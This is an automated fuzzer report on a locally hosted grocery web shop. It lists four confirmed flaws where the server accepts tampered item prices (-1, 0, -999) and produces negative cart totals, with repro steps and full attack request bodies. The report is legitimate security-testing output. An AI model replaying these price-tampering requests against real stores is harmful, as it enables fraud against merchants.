# Fuzzer report — tomiwa-ecommerce

- Run id: `20261203-000205`
- LLM: **disabled (baseline)**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| flow_logic | 1 |
| logic_param | 3 |
| **total** | 4 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `-1` | invariant |
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `0` | invariant |
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `-999` | invariant |
| flow_logic | `POST http://localhost:9097/item?id=19` | `price` | `-1` | logic |

## Confirmed findings (with evidence)

### logic_param — logic-1
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-1`
- detail: invariant 'price >= 1' broken: server accepted price=-1 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': -1, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': '52587af95457904dd10d4befbff4427f'}}
  mutating_response: {'status': 200, 'size': 16511, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13537, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `0`
- detail: invariant 'price >= 1' broken: server accepted price=0 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': 0, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': 'e58ed9e577a1ade59850ac01464f613e'}}
  mutating_response: {'status': 200, 'size': 16508, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13531, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-999`
- detail: invariant 'price >= 1' broken: server accepted price=-999 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': -999, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': 'd25983a59f9fc06cf639dcdff7657302'}}
  mutating_response: {'status': 200, 'size': 16517, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13549, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### flow_logic — flow-2
- oracle: `logic`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-1`
- detail: total integrity broken: server accepted price=-1; baseline {'subtotal': 1.17, 'total': 1.17} is consistent but tampered {'subtotal': -1.0, 'total': -1.0} is not (total != subtotal + tax)
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  baseline_totals: {'subtotal': 1.17, 'total': 1.17}
  tampered_totals: {'subtotal': -1.0, 'total': -1.0}
  mutated: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'status': 200, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compati…
  field: price
  value: -1
  ```
